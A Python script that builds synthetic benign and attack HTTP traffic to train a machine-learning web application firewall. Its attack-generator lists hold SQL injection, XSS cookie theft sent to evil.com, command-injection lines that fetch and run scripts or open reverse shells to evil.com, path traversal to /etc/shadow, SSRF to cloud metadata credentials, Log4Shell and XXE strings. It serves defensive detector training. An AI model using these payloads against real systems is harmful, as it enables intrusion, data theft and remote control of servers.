"""
AIWAF - Synthetic HTTP Traffic Generator

This script creates realistic, modern HTTP traffic samples (both benign traffic and
various web attacks like SQLi, XSS, SSRF, Command Injection, etc.). 

The generated data supplements older baseline datasets (like CSIC 2010) with 
modern headers, APIs, and attack patterns. Output is saved to the dataset folder.
"""

import argparse
import os
import random
import string
import base64
import json
import uuid
from datetime import datetime, timedelta
from typing import List, Dict, Tuple
import warnings
warnings.filterwarnings("ignore")

import pandas as pd
import numpy as np
from faker import Faker

fake = Faker()
random.seed(42)
np.random.seed(42)

# set target folder structure
BASE_DIR = "ai_based_waf_v2_ml_pipeline"
DATASET_DIR = os.path.join(BASE_DIR, "01_datasets")
os.makedirs(DATASET_DIR, exist_ok=True)

# default row counts
NORMAL_COUNT = 10_000
ATTACK_COUNT = 10_000

# breakdown for attack types
ATTACK_DISTRIBUTION = {
    "sqli": 0.20,
    "xss": 0.18,
    "path_traversal": 0.10,
    "cmdi": 0.10,
    "ssrf": 0.08,
    "log4shell": 0.07,
    "xxe": 0.06,
    "jwt_abuse": 0.06,
    "graphql_abuse": 0.07,
    "rest_abuse": 0.05,
    "csrf": 0.03,
}

# breakdown for normal traffic types
NORMAL_DISTRIBUTION = {
    "browser": 0.50,
    "mobile": 0.25,
    "api_client": 0.20,
    "graphql": 0.05,
}

# sample user agents
BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
]

MOBILE_UAS = [
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-S908B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPad; CPU OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 13; SM-A546B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
]

API_UAS = [
    "axios/1.6.2",
    "python-requests/2.31.0",
    "node-fetch/3.3.2",
    "okhttp/4.12.0",
    "PostmanRuntime/7.36.0",
    "insomnia/2023.5.8",
    "curl/8.4.0",
    "Go-http-client/1.1",
    "Java/17.0.9",
    "Apache-HttpClient/4.5.14",
]

SCANNER_UAS = [
    "sqlmap/1.7.11#stable (https://sqlmap.org)",
    "Nikto/2.1.6",
    "Mozilla/5.0 (compatible; Nuclei/2.9.15)",
    "python-requests/2.28.0 BurpSuite",
    "Hydra v9.5",
    "DirBuster-1.0-RC1",
    "gobuster/3.6",
    "wfuzz/3.1.0",
    "Nessus SOAP",
    "masscan/1.3.2",
    "zgrab/0.x",
    "Mozilla/5.0 zgrab/0.x",
]

# common endpoints for routing
REST_ENDPOINTS = [
    "/api/v1/users", "/api/v1/users/{id}", "/api/v1/products",
    "/api/v1/products/{id}", "/api/v1/orders", "/api/v1/orders/{id}",
    "/api/v2/auth/login", "/api/v2/auth/logout", "/api/v2/auth/refresh",
    "/api/v1/cart", "/api/v1/cart/items", "/api/v1/checkout",
    "/api/v1/payments", "/api/v1/payments/{id}",
    "/api/v1/search", "/api/v1/categories", "/api/v1/reviews",
    "/api/v1/notifications", "/api/v1/profile", "/api/v1/settings",
    "/api/v1/addresses", "/api/v1/wishlist", "/api/v1/coupons",
    "/api/health", "/api/status", "/api/metrics",
]

BROWSER_PATHS = [
    "/", "/home", "/about", "/contact", "/login", "/register",
    "/products", "/products/{id}", "/products/category/{cat}",
    "/cart", "/checkout", "/profile", "/settings", "/dashboard",
    "/search", "/blog", "/blog/{slug}", "/faq", "/support",
    "/orders", "/orders/{id}", "/wishlist", "/compare",
    "/reset-password", "/verify-email", "/logout",
]

GRAPHQL_ENDPOINT = "/graphql"


def _random_path(paths: List[str]) -> str:
    # replace template vars in url path
    path = random.choice(paths)
    path = path.replace("{id}", str(random.randint(1, 9999)))
    path = path.replace("{cat}", random.choice(["electronics", "clothing", "shoes", "books", "food"]))
    path = path.replace("{slug}", fake.slug())
    return path


def _random_cookie() -> str:
    # fake browser cookie string
    sid = base64.b64encode(os.urandom(24)).decode()
    csrf = base64.b64encode(os.urandom(16)).decode()[:22]
    return f"session={sid}; csrf_token={csrf}; _ga=GA1.1.{random.randint(10**9, 10**10-1)}.{random.randint(10**9, 10**10-1)}"


def _random_jwt() -> str:
    # generate a dummy valid jwt format
    header = base64.b64encode(b'{"alg":"HS256","typ":"JWT"}').decode().rstrip("=")
    payload = base64.b64encode(json.dumps({
        "sub": str(random.randint(1000, 99999)),
        "email": fake.email(),
        "role": random.choice(["user", "customer"]),
        "iat": int(datetime.now().timestamp()),
        "exp": int((datetime.now() + timedelta(hours=24)).timestamp()),
    }).encode()).decode().rstrip("=")
    sig = base64.b64encode(os.urandom(32)).decode().rstrip("=")
    return f"{header}.{payload}.{sig}"


# normal traffic generators
def generate_browser_request() -> Dict:
    method = random.choices(["GET", "POST", "PUT", "DELETE"], weights=[0.65, 0.25, 0.07, 0.03])[0]
    path = _random_path(BROWSER_PATHS)
    ua = random.choice(BROWSER_UAS)
    host = random.choice(["shop.example.com", "store.mysite.com", "ecommerce.demo.com", "api.shopapp.io"])

    query = ""
    body = ""
    ct = ""

    if method == "GET" and random.random() < 0.4:
        query = random.choice([
            f"page={random.randint(1,50)}&limit={random.choice([10,20,50])}",
            f"q={fake.word()}&category={fake.word()}",
            f"id={random.randint(1,9999)}",
            f"sort={random.choice(['price','name','date'])}&order={random.choice(['asc','desc'])}",
            f"filter={fake.word()}&min_price={random.randint(1,100)}&max_price={random.randint(100,1000)}",
        ])

    if method in ("POST", "PUT"):
        ct = random.choice([
            "application/x-www-form-urlencoded",
            "application/json",
            "multipart/form-data",
        ])
        if "json" in ct:
            body = json.dumps({
                "username": fake.user_name(),
                "email": fake.email(),
                "password": fake.password(),
                "name": fake.name(),
            })
        else:
            body = f"username={fake.user_name()}&email={fake.email()}&password={fake.password()}"

    url = f"https://{host}{path}"
    if query:
        url += f"?{query}"

    return {
        "method": method,
        "url": url,
        "host": host,
        "user_agent": ua,
        "content_type": ct,
        "content_length": str(len(body)) if body else "0",
        "cookie": _random_cookie() if random.random() < 0.7 else "",
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "content": body,
        "classification": "normal",
    }


def generate_mobile_request() -> Dict:
    method = random.choices(["GET", "POST", "PUT", "DELETE", "PATCH"], weights=[0.50, 0.28, 0.12, 0.05, 0.05])[0]
    path = _random_path(REST_ENDPOINTS)
    ua = random.choice(MOBILE_UAS)
    host = random.choice(["api.shopapp.io", "mobile-api.store.com", "app.ecommerce.io", "mapi.demo.com"])

    body = ""
    ct = "application/json"
    query = ""

    if method == "GET" and random.random() < 0.5:
        query = random.choice([
            f"page={random.randint(1,20)}&per_page={random.choice([10,20,25])}",
            f"search={fake.word()}",
            f"category_id={random.randint(1,50)}&in_stock=true",
        ])

    if method in ("POST", "PUT", "PATCH"):
        body = json.dumps(random.choice([
            {"product_id": random.randint(1, 9999), "quantity": random.randint(1, 10)},
            {"name": fake.name(), "phone": fake.phone_number(), "address": fake.address()},
            {"rating": random.randint(1, 5), "review": fake.sentence()},
            {"coupon_code": fake.bothify("SAVE##??"), "apply": True},
        ]))

    url = f"https://{host}{path}"
    if query:
        url += f"?{query}"

    return {
        "method": method,
        "url": url,
        "host": host,
        "user_agent": ua,
        "content_type": ct,
        "content_length": str(len(body)) if body else "0",
        "cookie": "",
        "accept": "application/json",
        "content": body,
        "classification": "normal",
        "authorization": f"Bearer {_random_jwt()}" if random.random() < 0.8 else "",
    }


def generate_api_client_request() -> Dict:
    method = random.choices(["GET", "POST", "PUT", "DELETE", "PATCH"], weights=[0.40, 0.30, 0.15, 0.08, 0.07])[0]
    path = _random_path(REST_ENDPOINTS)
    ua = random.choice(API_UAS)
    host = random.choice(["api.service.com", "rest.platform.io", "backend.app.com", "api.v2.store.io"])
    body = ""
    ct = "application/json"

    if method in ("POST", "PUT", "PATCH"):
        body = json.dumps({
            fake.word(): fake.word(),
            fake.word(): random.randint(1, 1000),
            "timestamp": datetime.utcnow().isoformat(),
            "request_id": str(uuid.uuid4()),
        })

    url = f"https://{host}{path}"

    return {
        "method": method,
        "url": url,
        "host": host,
        "user_agent": ua,
        "content_type": ct,
        "content_length": str(len(body)) if body else "0",
        "cookie": "",
        "accept": "application/json",
        "content": body,
        "classification": "normal",
        "authorization": f"Bearer {_random_jwt()}" if random.random() < 0.9 else "",
    }


def generate_graphql_normal_request() -> Dict:
    host = random.choice(["api.shopapp.io", "graphql.store.com"])
    queries = [
        '{"query":"{ products(first:10) { id name price category { name } } }"}',
        '{"query":"{ user(id:\\"' + str(random.randint(1, 9999)) + '\\") { name email orders { id total } } }"}',
        '{"query":"query GetProduct($id:ID!) { product(id:$id) { name price stock } }","variables":{"id":"' + str(random.randint(1, 9999)) + '"}}',
        '{"query":"mutation AddToCart($productId:ID!,$qty:Int!) { addToCart(productId:$productId,quantity:$qty) { success cart { total } } }","variables":{"productId":"' + str(random.randint(1, 999)) + '","qty":' + str(random.randint(1, 5)) + '}}',
        '{"query":"{ categories { id name productCount } }"}',
    ]
    body = random.choice(queries)
    return {
        "method": "POST",
        "url": f"https://{host}{GRAPHQL_ENDPOINT}",
        "host": host,
        "user_agent": random.choice(API_UAS + BROWSER_UAS),
        "content_type": "application/json",
        "content_length": str(len(body)),
        "cookie": _random_cookie() if random.random() < 0.5 else "",
        "accept": "application/json",
        "content": body,
        "classification": "normal",
        "authorization": f"Bearer {_random_jwt()}" if random.random() < 0.7 else "",
    }


# helpers for attack generator functions
def _attack_host() -> str:
    return random.choice(["shop.example.com", "api.store.com", "ecommerce.demo.com", "app.shopapp.io"])

def _attack_ua() -> str:
    return random.choice(SCANNER_UAS + BROWSER_UAS[:3])


# sqli patterns
SQLI_PAYLOADS = [
    "' OR '1'='1' --", "' OR 1=1 --", "admin'--", "' OR 'x'='x",
    "1' OR '1'='1", "') OR ('1'='1", "' OR 1=1#", "1 OR 1=1",
    "1 UNION SELECT NULL--", "1 UNION SELECT username,password FROM users--",
    "1 UNION ALL SELECT NULL,NULL,NULL--",
    "' UNION SELECT 1,table_name FROM information_schema.tables--",
    "1 UNION SELECT 1,2,3,4,5--",
    "1 AND 1=1", "1 AND 1=2", "1 AND SUBSTRING(username,1,1)='a'",
    "' AND (SELECT COUNT(*) FROM users)>0 --",
    "'; WAITFOR DELAY '0:0:5'--", "1; SELECT SLEEP(5)--",
    "' OR SLEEP(5)--", "1 AND SLEEP(3)--", "'; SELECT pg_sleep(5)--",
    "1; DROP TABLE users--", "1; INSERT INTO users VALUES('hacker','hacked')--",
    "'; DELETE FROM products WHERE '1'='1",
    "' OR 1=1 INTO OUTFILE '/var/www/shell.php'--",
    "1 AND LOAD_FILE('/etc/passwd')--",
    "%27 OR %271%27%3D%271", "1%27%20OR%20%271%27%3D%271",
    "%31%20%55%4e%49%4f%4e%20%53%45%4c%45%43%54",
]

def generate_sqli_request() -> Dict:
    host = _attack_host()
    payload = random.choice(SQLI_PAYLOADS)
    method = random.choice(["GET", "POST", "GET", "GET"])

    if method == "GET":
        param = random.choice(["id", "user", "username", "search", "q", "product_id", "order_id", "category", "page"])
        url = f"https://{host}{random.choice(['/login','/search','/product','/api/v1/users','/profile'])}?{param}={payload}"
        body = ""
        ct = ""
    else:
        url = f"https://{host}{random.choice(['/login','/api/v1/auth/login','/register'])}"
        param = random.choice(["username", "email", "password"])
        body = f"{param}={payload}&password=test123"
        ct = "application/x-www-form-urlencoded"

    return {
        "method": method, "url": url, "host": host,
        "user_agent": _attack_ua(), "content_type": ct,
        "content_length": str(len(body)), "cookie": "", "accept": "*/*",
        "content": body, "classification": "anomalous",
    }


# xss patterns
XSS_PAYLOADS = [
    "<script>alert(1)</script>", "<script>alert(document.cookie)</script>",
    "<script>document.location='http://evil.com/?c='+document.cookie</script>",
    "<img src=x onerror=alert(1)>", "<img src=x onerror=document.location='//evil.com'>",
    "<svg onload=alert(1)>", "<body onload=alert(1)>",
    "<input autofocus onfocus=alert(1)>", "<select onchange=alert(1)>",
    "javascript:alert(1)", "javascript:document.cookie",
    "<a href=javascript:alert(1)>click</a>",
    "<script>eval(atob('YWxlcnQoMSk='))</script>",
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "%3Cscript%3Ealert(1)%3C/script%3E",
    "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",
    "<img src=1 href=1 onerror=\"javascript:alert(1)\">",
    "<iframe src=javascript:alert(1)>",
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>",
    '{"name":"<script>alert(1)</script>","email":"test@test.com"}',
    "{{7*7}}", "{{constructor.constructor('alert(1)')()}}",
]

def generate_xss_request() -> Dict:
    host = _attack_host()
    payload = random.choice(XSS_PAYLOADS)
    method = random.choice(["GET", "POST", "POST", "GET"])

    if method == "GET":
        param = random.choice(["q", "search", "name", "comment", "redirect", "url", "ref", "msg"])
        url = f"https://{host}{random.choice(['/search','/profile','/comment','/feedback'])}?{param}={payload}"
        body = ""
        ct = ""
    else:
        url = f"https://{host}{random.choice(['/comment','/review','/api/v1/reviews','/feedback'])}"
        param = random.choice(["comment", "name", "review", "message", "content"])
        ct = random.choice(["application/x-www-form-urlencoded", "application/json"])
        if "json" in ct:
            body = json.dumps({param: payload, "rating": random.randint(1, 5)})
        else:
            body = f"{param}={payload}&submit=1"

    return {
        "method": method, "url": url, "host": host,
        "user_agent": _attack_ua(), "content_type": ct,
        "content_length": str(len(body)), "cookie": "", "accept": "*/*",
        "content": body, "classification": "anomalous",
    }


# directory traversal patterns
PATH_TRAVERSAL_PAYLOADS = [
    "../../etc/passwd", "../../../etc/passwd", "../../../../etc/shadow",
    "../../../../../../etc/passwd", "../../../proc/self/environ",
    "../../windows/system32/drivers/etc/hosts",
    "../../../../../../windows/win.ini",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "%2e%2e/%2e%2e/etc/passwd",
    "..%2f..%2fetc%2fpasswd",
    "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    "../../etc/passwd%00", "../../etc/passwd%00.jpg",
    "/etc/passwd", "/etc/shadow", "/etc/hosts",
    "/proc/self/environ", "/proc/version",
    "/var/log/apache2/access.log",
    "C:\\windows\\system32\\cmd.exe",
    "C:/windows/system32/drivers/etc/hosts",
    "..\\..\\windows\\system32\\cmd.exe",
]

def generate_path_traversal_request() -> Dict:
    host = _attack_host()
    payload = random.choice(PATH_TRAVERSAL_PAYLOADS)
    param = random.choice(["file", "path", "page", "template", "include", "doc", "dir", "load", "read"])
    url = f"https://{host}{random.choice(['/download','/file','/static','/assets','/api/v1/files'])}?{param}={payload}"

    return {
        "method": "GET", "url": url, "host": host,
        "user_agent": _attack_ua(), "content_type": "",
        "content_length": "0", "cookie": "", "accept": "*/*",
        "content": "", "classification": "anomalous",
    }


# command injection patterns
CMDI_PAYLOADS = [
    "; ls -la", "| ls -la", "; cat /etc/passwd", "| cat /etc/passwd",
    "; whoami", "| whoami", "& whoami", "&& whoami",
    "; id", "| id", "`id`", "$(id)", "$(whoami)",
    "; wget http://evil.com/shell.sh -O /tmp/shell.sh; bash /tmp/shell.sh",
    "; curl http://evil.com/c2 -d $(cat /etc/passwd)",
    "| nc -e /bin/sh evil.com 4444",
    "; bash -i >& /dev/tcp/evil.com/4444 0>&1",
    "; powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://evil.com/ps.ps1')\"",
    "| powershell -enc JABjAGwAaQBlAG4AdA==",
    "; sleep 5", "| sleep 5", "& ping -c 5 127.0.0.1",
    "; touch /tmp/pwned", "$(sleep 5)",
    "127.0.0.1; ls -la; cat /etc/passwd",
    "localhost | cat /etc/shadow | base64",
]

def generate_cmdi_request() -> Dict:
    host = _attack_host()
    payload = random.choice(CMDI_PAYLOADS)
    method = random.choice(["GET", "POST"])

    if method == "GET":
        param = random.choice(["host", "ip", "url", "cmd", "exec", "ping", "lookup", "query", "target"])
        url = f"https://{host}{random.choice(['/ping','/lookup','/dns','/api/v1/network/check'])}?{param}={payload}"
        body = ""
        ct = ""
    else:
        url = f"https://{host}{random.choice(['/api/v1/system/ping','/admin/exec','/tools/ping'])}"
        ct = "application/json"
        body = json.dumps({"host": payload, "count": 4})

    return {
        "method": method, "url": url, "host": host,
        "user_agent": _attack_ua(), "content_type": ct,
        "content_length": str(len(body)), "cookie": "", "accept": "*/*",
        "content": body, "classification": "anomalous",
    }


# ssrf payloads
SSRF_PAYLOADS = [
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "http://localhost/admin", "http://127.0.0.1/admin",
    "http://127.0.0.1:8080/", "http://0.0.0.0:8080/",
    "http://internal-service:8080/api/internal",
    "http://10.0.0.1/", "http://192.168.1.1/",
    "http://[::1]/", "http://0x7f000001/",
    "http://2130706433/",
    "file:///etc/passwd", "file:///C:/windows/system32/drivers/etc/hosts",
    "dict://127.0.0.1:6379/info",
    "ftp://127.0.0.1:21/",
    "gopher://127.0.0.1:25/_EHLO%20evil.com",
    "http://localtest.me/", "http://spoofed.burpcollaborator.net/",
]

def generate_ssrf_request() -> Dict:
    host = _attack_host()
    payload = random.choice(SSRF_PAYLOADS)
    param = random.choice(["url", "redirect", "webhook", "callback", "proxy", "target", "dest", "next", "goto"])
    method = random.choice(["GET", "POST"])

    if method == "GET":
        url = f"https://{host}{random.choice(['/api/v1/fetch','/proxy','/redirect','/webhook'])}?{param}={payload}"
        body = ""
        ct = ""
    else:
        url = f"https://{host}{random.choice(['/api/v1/integrations/webhook','/api/v1/import'])}"
        ct = "application/json"
        body = json.dumps({param: payload, "method": "GET"})

    return {
        "method": method, "url": url, "host": host,
        "user_agent": _attack_ua(), "content_type": ct,
        "content_length": str(len(body)), "cookie": "", "accept": "*/*",
        "content": body, "classification": "anomalous",
    }


# jndi log4j injection strings
LOG4SHELL_PAYLOADS = [
    "${jndi:ldap://evil.com/a}",
    "${jndi:ldaps://evil.com/a}",
    "${jndi:rmi://evil.com/a}",
    "${jndi:dns://evil.com/a}",
    "${${lower:j}ndi:${lower:l}dap://evil.com/a}",
    "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://evil.com/a}",
    "${j${::-n}di:ldap://evil.com/a}",
    "${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//evil.com/a}",
    "${jndi:ldap://127.0.0.1#.evil.com/a}",
    "${jndi:${lower:l}${lower:d}a${lower:p}://evil.com/a}",
]

def generate_log4shell_request() -> Dict:
    host = _attack_host()
    payload = random.choice(LOG4SHELL_PAYLOADS)
    inject_header = random.choice(["user_agent", "content_type", "accept"])
    url = f"https://{host}{random.choice(REST_ENDPOINTS)}"

    return {
        "method": random.choice(["GET", "POST"]),
        "url": url,
        "host": host,
        "user_agent": payload if inject_header == "user_agent" else random.choice(BROWSER_UAS),
        "content_type": payload if inject_header == "content_type" else "application/json",
        "content_length": "0",
        "cookie": "",
        "accept": "*/*",
        "content": json.dumps({"input": payload}),
        "classification": "anomalous",
    }


# xml payloads
XXE_PAYLOADS = [
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
    '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY file SYSTEM "file:///etc/shadow">]><data>&file;</data>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "http://evil.com/xxe">]><test>&xxe;</test>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.com/evil.dtd"> %xxe;]><foo/>',
    '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]><lolz>&lol2;</lolz>',
]

def generate_xxe_request() -> Dict:
    host = _attack_host()
    payload = random.choice(XXE_PAYLOADS)
    url = f"https://{host}{random.choice(['/api/v1/import','/api/v1/upload','/xml','/soap','/api/parse'])}"

    return {
        "method": "POST", "url": url, "host": host,
        "user_agent": _attack_ua(),
        "content_type": random.choice(["application/xml", "text/xml"]),
        "content_length": str(len(payload)), "cookie": "", "accept": "*/*",
        "content": payload, "classification": "anomalous",
    }


# forged jwt signatures and headers
def generate_jwt_abuse_request() -> Dict:
    host = _attack_host()
    attack = random.choice(["alg_none", "alg_confusion", "weak_secret", "kid_injection"])

    if attack == "alg_none":
        header = base64.b64encode(b'{"alg":"none","typ":"JWT"}').decode().rstrip("=")
        payload = base64.b64encode(json.dumps({"sub": "1", "role": "admin", "exp": 9999999999}).encode()).decode().rstrip("=")
        token = f"{header}.{payload}."
    elif attack == "alg_confusion":
        header = base64.b64encode(b'{"alg":"HS256","typ":"JWT"}').decode().rstrip("=")
        payload = base64.b64encode(json.dumps({"sub": "1", "role": "admin"}).encode()).decode().rstrip("=")
        token = f"{header}.{payload}.forged_signature_using_public_key"
    elif attack == "weak_secret":
        header = base64.b64encode(b'{"alg":"HS256","typ":"JWT"}').decode().rstrip("=")
        payload = base64.b64encode(json.dumps({"sub": "999", "role": "admin", "email": "attacker@evil.com"}).encode()).decode().rstrip("=")
        token = f"{header}.{payload}.brute_forced_secret"
    else:
        header = base64.b64encode(json.dumps({"alg": "HS256", "typ": "JWT", "kid": "../../dev/null"}).encode()).decode().rstrip("=")
        payload = base64.b64encode(json.dumps({"sub": "1", "role": "admin"}).encode()).decode().rstrip("=")
        token = f"{header}.{payload}.injected"

    url = f"https://{host}{random.choice(REST_ENDPOINTS)}"

    return {
        "method": random.choice(["GET", "POST", "PUT", "DELETE"]),
        "url": url,
        "host": host,
        "user_agent": random.choice(API_UAS),
        "content_type": "application/json",
        "content_length": "0",
        "cookie": "",
        "accept": "application/json",
        "content": json.dumps({"action": "admin_action", "token": token}),
        "classification": "anomalous",
        "authorization": f"Bearer {token}",
    }


# graphql query abuse
GRAPHQL_ATTACK_PAYLOADS = [
    '{"query":"{ __schema { types { name fields { name } } } }"}',
    '{"query":"{ __type(name:\\"User\\") { fields { name type { name } } } }"}',
    '{"query":"query($id:ID!){user(id:$id){name email}}","variables":{"id":"1 UNION SELECT username,password FROM users--"}}',
    '{"query":"query($name:String!){search(name:$name){id}}","variables":{"name":"<script>alert(1)</script>"}}',
    '{"query":"{ products { reviews { user { orders { products { reviews { user { name } } } } } } } }"}',
    '[{"query":"{ user(id:\\"1\\"){name}"},{"query":"{ user(id:\\"2\\"){name}"},{"query":"{ user(id:\\"3\\"){name}"}]',
    '{"query":"{ a:user(id:\\"1\\"){name} b:user(id:\\"2\\"){name} c:user(id:\\"3\\"){name} d:user(id:\\"4\\"){name} e:user(id:\\"5\\"){name} }"}',
    '{"query":"mutation { deleteUser(id:\\"../../../etc/passwd\\") { success } }"}',
]

def generate_graphql_abuse_request() -> Dict:
    host = _attack_host()
    body = random.choice(GRAPHQL_ATTACK_PAYLOADS)
    return {
        "method": "POST",
        "url": f"https://{host}{GRAPHQL_ENDPOINT}",
        "host": host,
        "user_agent": random.choice(API_UAS + SCANNER_UAS[:3]),
        "content_type": "application/json",
        "content_length": str(len(body)),
        "cookie": "",
        "accept": "application/json",
        "content": body,
        "classification": "anomalous",
    }


# rest api misuse
def generate_rest_abuse_request() -> Dict:
    host = _attack_host()
    attack = random.choice(["idor", "mass_assignment", "verb_tampering", "parameter_pollution", "rate_abuse"])

    if attack == "idor":
        victim_id = random.randint(1, 99999)
        url = f"https://{host}/api/v1/users/{victim_id}/orders"
        body = ""
        method = "GET"
        ct = ""
    elif attack == "mass_assignment":
        url = f"https://{host}/api/v1/users/{random.randint(1, 9999)}"
        method = "PUT"
        ct = "application/json"
        body = json.dumps({
            "name": fake.name(),
            "email": fake.email(),
            "role": "admin",
            "is_admin": True,
            "balance": 999999.99,
        })
    elif attack == "verb_tampering":
        url = f"https://{host}/api/v1/admin/users"
        method = random.choice(["TRACE", "CONNECT", "OPTIONS", "HEAD"])
        body = ""
        ct = ""
    elif attack == "parameter_pollution":
        uid = random.randint(1, 9999)
        url = f"https://{host}/api/v1/users?id={uid}&id=1&id=0&role=admin&role=user&admin=true"
        method = "GET"
        body = ""
        ct = ""
    else:
        url = f"https://{host}/api/v2/auth/login"
        method = "POST"
        ct = "application/json"
        body = json.dumps({"email": fake.email(), "password": fake.password()})

    return {
        "method": method, "url": url, "host": host,
        "user_agent": random.choice(API_UAS + SCANNER_UAS),
        "content_type": ct, "content_length": str(len(body)),
        "cookie": "", "accept": "application/json",
        "content": body, "classification": "anomalous",
    }


# simulated csrf requests
def generate_csrf_request() -> Dict:
    host = _attack_host()
    evil_origin = f"http://evil-{fake.domain_name()}"
    method = "POST"
    url = f"https://{host}{random.choice(['/api/v1/users/password','/api/v1/profile','/transfer','/settings'])}"
    body = random.choice([
        f"amount=9999&to_account={random.randint(10**9, 10**10-1)}&csrf_token=",
        "new_email=attacker@evil.com&csrf_token=invalid",
        "new_password=hacked123&confirm=hacked123&csrf_token=",
        json.dumps({"action": "delete_account", "csrf": "bypassed"}),
    ])
    ct = "application/x-www-form-urlencoded" if "=" in body and "{" not in body else "application/json"

    return {
        "method": method, "url": url, "host": host,
        "user_agent": random.choice(BROWSER_UAS),
        "content_type": ct, "content_length": str(len(body)),
        "cookie": _random_cookie(),
        "accept": "text/html,*/*",
        "content": body, "classification": "anomalous",
        "referer": f"{evil_origin}/attack.html",
        "origin": evil_origin,
    }


ATTACK_GENERATORS = {
    "sqli": generate_sqli_request,
    "xss": generate_xss_request,
    "path_traversal": generate_path_traversal_request,
    "cmdi": generate_cmdi_request,
    "ssrf": generate_ssrf_request,
    "log4shell": generate_log4shell_request,
    "xxe": generate_xxe_request,
    "jwt_abuse": generate_jwt_abuse_request,
    "graphql_abuse": generate_graphql_abuse_request,
    "rest_abuse": generate_rest_abuse_request,
    "csrf": generate_csrf_request,
}

NORMAL_GENERATORS = {
    "browser": generate_browser_request,
    "mobile": generate_mobile_request,
    "api_client": generate_api_client_request,
    "graphql": generate_graphql_normal_request,
}


def generate_synthetic_dataset(n_normal: int = NORMAL_COUNT, n_attack: int = ATTACK_COUNT) -> pd.DataFrame:
    # generate normal traffic samples
    print(f"\nGenerating {n_normal:,} normal requests...")
    normal_rows = []
    for traffic_type, fraction in NORMAL_DISTRIBUTION.items():
        count = int(n_normal * fraction)
        gen = NORMAL_GENERATORS[traffic_type]
        for _ in range(count):
            normal_rows.append(gen())
        print(f"  {traffic_type:12s}: {count:,} rows")

    # generate anomalous traffic samples
    print(f"\nGenerating {n_attack:,} attack requests...")
    attack_rows = []
    for attack_type, fraction in ATTACK_DISTRIBUTION.items():
        count = int(n_attack * fraction)
        gen = ATTACK_GENERATORS[attack_type]
        for _ in range(count):
            try:
                attack_rows.append(gen())
            except Exception:
                attack_rows.append(generate_sqli_request())
        print(f"  {attack_type:18s}: {count:,} rows")

    all_rows = normal_rows + attack_rows
    random.shuffle(all_rows)

    df = pd.DataFrame(all_rows)

    # make sure expected columns exist
    for col in [
        "method", "url", "host", "user_agent", "content_type",
        "content_length", "cookie", "accept", "content",
        "classification", "authorization", "referer", "origin"
    ]:
        if col not in df.columns:
            df[col] = ""
    df = df.fillna("")

    print(f"\nSynthetic dataset generated:")
    print(f"  Total rows : {len(df):,}")
    print(f"  Normal     : {(df['classification'] == 'normal').sum():,}")
    print(f"  Anomalous  : {(df['classification'] == 'anomalous').sum():,}")
    print(f"  Columns    : {list(df.columns)}\n")
    return df


def merge_with_csic(csic_path: str, synthetic_df: pd.DataFrame) -> pd.DataFrame:
    # helper to merge csic if supplied directly
    print(f"Loading CSIC 2010 from: {csic_path}")
    csic = pd.read_csv(csic_path, low_memory=False)
    csic.columns = csic.columns.str.strip().str.lower().str.replace(" ", "_")

    rename_map = {
        "lenght": "content_length", "length": "content_length",
        "body": "content", "payload": "content",
        "label": "classification", "class": "classification",
        "type": "classification",
    }
    csic.rename(columns={k: v for k, v in rename_map.items() if k in csic.columns}, inplace=True)

